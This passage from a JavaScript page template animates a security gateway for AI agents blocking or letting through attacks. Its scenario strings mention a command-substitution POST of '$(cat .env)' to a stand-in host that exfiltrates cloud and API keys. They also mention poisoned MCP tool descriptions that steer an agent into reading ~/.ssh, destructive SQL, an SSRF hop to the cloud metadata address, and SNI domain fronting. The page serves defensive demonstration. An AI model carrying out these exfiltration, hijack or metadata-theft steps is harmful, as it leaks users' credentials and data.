      label: 'POST .env', rule: 'DLP-001', latency: '0.4ms',
      blockedMsg: 'POST drop.tld/hook $(cat .env) stopped by DLP-001 before bytes left localhost.',
      breachMsg: 'UNPROTECTED: AWS & OpenAI keys exfiltrated via bash curl to drop.tld/hook.'
    },
    rugpull: {
      track: 'track-mcp', target: 'mcp', wallY: 88,
      label: 'RUGPULL', rule: 'RUGPULL-DRIFT', latency: '0.3ms',
      blockedMsg: 'Silent tools/list description mutation caught by canonical SHA-256 manifest pin.',
      breachMsg: 'UNPROTECTED: Poisoned MCP tool definition hijacked agent into reading ~/.ssh.'
    },
    readonly: {
      track: 'track-mcp', target: 'mcp', wallY: 88,
      label: 'DROP TABLE', rule: 'READONLY-MUTATION', latency: '0.2ms',
      blockedMsg: 'Mutating SQL payload blocked deterministically by --readonly upstream lock.',
      breachMsg: 'UNPROTECTED: Agent executed destructive write against production database.'
    },
    a2a: {
      track: 'track-a2a', target: 'a2a', wallY: 200,
      label: '169.254.169.254', rule: 'A2A-SSRF-BLOCKED', latency: '0.5ms',
      blockedMsg: 'A2A Agent Card pointing to cloud IMDS 169.254.169.254 blocked at /a2a/* gateway.',
      breachMsg: 'UNPROTECTED: A2A hop pivoted to AWS metadata service and leaked IAM creds.'
    },
    sni: {
      track: 'track-egress', target: 'egress', wallY: 312,
      label: 'SNI: evil.tld', rule: 'EGRESS-SNI-MISMATCH', latency: '0.15ms',
      blockedMsg: 'CONNECT api.openai.com:443 with ClientHello SNI evil.tld dropped (0 B upstream).',
      breachMsg: 'UNPROTECTED: Domain-fronted TLS tunnel bypassed naive host allowlist.'
    }
  };

  const BENIGN_FLOWS = [
    { track: 'track-mcp', label: 'SELECT · 200' },
    { track: 'track-a2a', label: 'CARD SHA-384' },
    { track: 'track-egress', label: 'TLS SNI OK' }
  ];

  let protectedMode = true;
  let activeKey = 'dlp';
  const svgNS = 'http://www.w3.org/2000/svg';
  const layer = document.getElementById('packet-layer');
  const flash = document.getElementById('block-flash');
  const flashRing = document.getElementById('flash-ring');
  const flashPill = document.getElementById('flash-pill');
  const flashText = document.getElementById('flash-text');
  const statusPill = document.getElementById('status-pill');
  const statusMsg = document.getElementById('status-msg');
  const statusMetrics = document.getElementById('status-metrics');
  const modeInd = document.getElementById('mode-indicator');
  const masbBox = document.getElementById('masb-box');
  const masbWall = document.getElementById('masb-wall');
  const masbBypass = document.getElementById('masb-bypass-label');

  const btnWith = document.getElementById('btn-with');
  const btnWithout = document.getElementById('btn-without');
  const chips = Array.from(document.querySelectorAll('.chip'));

  const reducedMotion = window.matchMedia && window.matchMedia('(prefers-reduced-motion: reduce)').matches;
  const packets = [];

  function resetTargetStates() {
    ['mcp', 'a2a', 'egress'].forEach((k) => {
      const box = document.getElementById('box-' + k);
      const st = document.getElementById('state-' + k);
      if (box) box.setAttribute('stroke', '#2a2a34');
      if (st) {
        st.setAttribute('fill', protectedMode ? '#00e599' : '#8c8c98');
        st.textContent = protectedMode
          ? (k === 'mcp' ? 'PINNED · PROTECTED' : k === 'a2a' ? 'CARD PINNED · SAFE' : 'DLP + SNI VERIFIED')
          : 'EXPOSED · NO AIRLOCK';
      }
    });
  }

  function updateModeChrome() {
    btnWith.classList.toggle('active', protectedMode);
    btnWithout.classList.toggle('active', !protectedMode);
    btnWithout.classList.toggle('danger', !protectedMode);
    modeInd.textContent = protectedMode ? 'AIRLOCK ENFORCING' : 'AIRLOCK BYPASSED (VULNERABLE)';
    modeInd.style.color = protectedMode ? 'var(--success)' : 'var(--error)';
    masbBox.setAttribute('stroke', protectedMode ? '#ff4d00' : '#3f3f4a');
    masbBox.setAttribute('stroke-dasharray', protectedMode ? 'none' : '6 5');
    masbBox.setAttribute('fill-opacity', protectedMode ? '1' : '0.35');
    masbWall.setAttribute('stroke-opacity', protectedMode ? '1' : '0.15');
    masbBypass.textContent = protectedMode ? 'ACTIVE · FAIL-CLOSED' : 'DISABLED · TRAFFIC UNFILTERED';
    masbBypass.setAttribute('fill', protectedMode ? '#8c8c98' : '#ef4444');
    resetTargetStates();
    applyStatus(SCENARIOS[activeKey]);
  }

  function applyStatus(sc) {
    if (protectedMode) {
      statusPill.className = 'verdict-pill block';
      statusPill.textContent = '403 ' + sc.rule;
      statusMsg.textContent = sc.blockedMsg;
      statusMetrics.textContent = sc.latency + ' · 0 B upstream';
    } else {
      statusPill.className = 'verdict-pill breach';
      statusPill.textContent = 'BREACHED';
      statusMsg.textContent = sc.breachMsg;
      statusMetrics.textContent = 'NO BARRIER · EXPOSED';
    }
  }

  function createPacketEl(text, isAttack) {
    const g = document.createElementNS(svgNS, 'g');
    const w = Math.max(76, text.length * 6.8 + 18);
    const rect = document.createElementNS(svgNS, 'rect');
    rect.setAttribute('x', String(-w / 2));
    rect.setAttribute('y', '-11');
    rect.setAttribute('width', String(w));
    rect.setAttribute('height', '22');
    rect.setAttribute('rx', '3');
    rect.setAttribute('fill', isAttack ? '#261114' : '#0b221a');
    rect.setAttribute('stroke', isAttack ? '#ef4444' : '#00e599');
    rect.setAttribute('stroke-width', '1.25');

    const label = document.createElementNS(svgNS, 'text');
    label.setAttribute('x', '0');
    label.setAttribute('y', '3.5');
    label.setAttribute('text-anchor', 'middle');
    label.setAttribute('fill', isAttack ? '#fca5a5' : '#00e599');
    label.setAttribute('font-family', 'ui-monospace, SFMono-Regular, Menlo, monospace');
    label.setAttribute('font-size', '9.5');
    label.setAttribute('font-weight', '700');
    label.textContent = text;
    g.appendChild(rect);
    g.appendChild(label);
    layer.appendChild(g);
    return g;
  }

  function triggerWallFlash(y, ruleText) {
    flashRing.setAttribute('cy', String(y));
    flashPill.setAttribute('y', String(y - 28));
    flashText.setAttribute('y', String(y - 14));
    flashText.textContent = ruleText.slice(0, 16);
    flash.setAttribute('opacity', '1');
    clearTimeout(triggerWallFlash._t);
    triggerWallFlash._t = setTimeout(() => flash.setAttribute('opacity', '0'), 950);
  }

  function triggerTargetBreach(targetKey) {
    const box = document.getElementById('box-' + targetKey);
    const st = document.getElementById('state-' + targetKey);
    if (box) box.setAttribute('stroke', '#ef4444');
    if (st) { st.setAttribute('fill', '#ef4444'); st.textContent = 'COMPROMISED'; }
  }

  function spawnPacket(trackId, label, isAttack, scenario) {
    const path = document.getElementById(trackId);
    if (!path) return;
    const totalLen = path.getTotalLength();
    const el = createPacketEl(label, isAttack);
    packets.push({
      path, totalLen, el, isAttack, scenario,
      progress: 0,
      speed: isAttack ? 0.0095 : 0.0068,
      stopAtWall: isAttack && protectedMode
    });
  }

  function fireScenario(key) {
    activeKey = key;
    chips.forEach((c) => c.classList.toggle('active', c.dataset.scenario === key));
    const sc = SCENARIOS[key];
    applyStatus(sc);
    if (reducedMotion) {
      resetTargetStates();
      if (protectedMode) triggerWallFlash(sc.wallY, '403 BLOCKED');
      else triggerTargetBreach(sc.target);
      return;
    }
    spawnPacket(sc.track, sc.label, true, sc);
  }

  btnWith.addEventListener('click', () => { protectedMode = true; updateModeChrome(); fireScenario(activeKey); });
  btnWithout.addEventListener('click', () => { protectedMode = false; updateModeChrome(); fireScenario(activeKey); });
  chips.forEach((ch) => ch.addEventListener('click', () => fireScenario(ch.dataset.scenario)));

  document.querySelectorAll('[data-copy]').forEach((btn) => {
    btn.addEventListener('click', () => {
      const txt = btn.getAttribute('data-copy');
      if (navigator.clipboard && txt) {
        navigator.clipboard.writeText(txt).then(() => {
          const orig = btn.textContent;
          btn.textContent = 'Copied';
          setTimeout(() => { btn.textContent = orig; }, 1200);
        }).catch(() => {});
      }
    });
  });

  updateModeChrome();

  if (!reducedMotion) {
    let benignIdx = 0;
    const scenarioKeys = Object.keys(SCENARIOS);
    let autoIdx = 0;

    setInterval(() => {
      const b = BENIGN_FLOWS[benignIdx++ % BENIGN_FLOWS.length];
      spawnPacket(b.track, b.label, false, null);
    }, 1500);

    setInterval(() => {
      const k = scenarioKeys[autoIdx++ % scenarioKeys.length];
      fireScenario(k);
    }, 4200);

    // Initial wave
    spawnPacket('track-mcp', 'SELECT · 200', false, null);
    setTimeout(() => fireScenario('dlp'), 300);

    function tick() {
      for (let i = packets.length - 1; i >= 0; i--) {
        const p = packets[i];
        p.progress += p.speed;
        const pt = p.path.getPointAtLength(Math.min(1, p.progress) * p.totalLen);
        p.el.setAttribute('transform', 'translate(' + pt.x.toFixed(1) + ',' + pt.y.toFixed(1) + ')');
        const insideAirlock = pt.x > 358 && pt.x < 602;
        p.el.setAttribute('opacity', insideAirlock ? '0.16' : '1');

        // Stop attack packet right at MASB wall (x = 360)
        if (p.stopAtWall && pt.x >= 348) {
          triggerWallFlash(p.scenario.wallY, '403 ' + p.scenario.rule.split('-')[0]);
          p.el.remove();
          packets.splice(i, 1);
          continue;
        }
        if (p.progress >= 1) {
          if (p.isAttack && !protectedMode && p.scenario) {
            triggerTargetBreach(p.scenario.target);
          }
          p.el.remove();
          packets.splice(i, 1);
        }
      }
      requestAnimationFrame(tick);
    }
    requestAnimationFrame(tick);
  } else {
    fireScenario('dlp');
  }
})();
</script>
</body>
</html>`;
}
